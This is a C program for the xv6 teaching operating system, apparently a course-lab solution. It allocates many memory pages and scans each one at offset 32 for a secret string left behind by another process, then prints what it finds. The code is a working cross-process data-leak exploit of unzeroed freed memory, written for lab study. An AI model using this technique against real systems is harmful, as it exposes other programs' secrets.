#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

int main(int argc, char *argv[]) {
  // Allocate many pages to ensure we get the one secret.c used
  int num_pages = 128;
  char *base = sbrk(4096 * num_pages);
  
  if(base == (char*)-1){
    exit(1);
  }
  
  // Search each page at offset 32 for the secret
  for(int i = 0; i < num_pages; i++){
    char *potential_secret = base + (i * 4096) + 32;
    
    // The secret is 8 bytes of hex digits, '.', or '/'
    // Check if all 8 bytes are printable and match the pattern
    int valid_count = 0;
    for(int j = 0; j < 8; j++){
      char c = potential_secret[j];
      if((c >= '0' && c <= '9') || 
         (c >= 'a' && c <= 'f') || 
         c == '.' || c == '/'){
        valid_count++;
      }
    }
    
    if(valid_count >= 6){
      write(2, potential_secret, 8);
      exit(0);
    }
  }

  // Fallback: search for any non-zero data at offset 32
  for(int i = 0; i < num_pages; i++){
    char *potential_secret = base + (i * 4096) + 32;

    // Check if there's any non-zero data at this location
    int has_data = 0;
    for(int j = 0; j < 8; j++){
      if(potential_secret[j] != 0){
        has_data = 1;
        break;
      }
    }

    if(has_data){
      write(2, potential_secret, 8);
      exit(0);
    }
  }
  exit(1);
  
}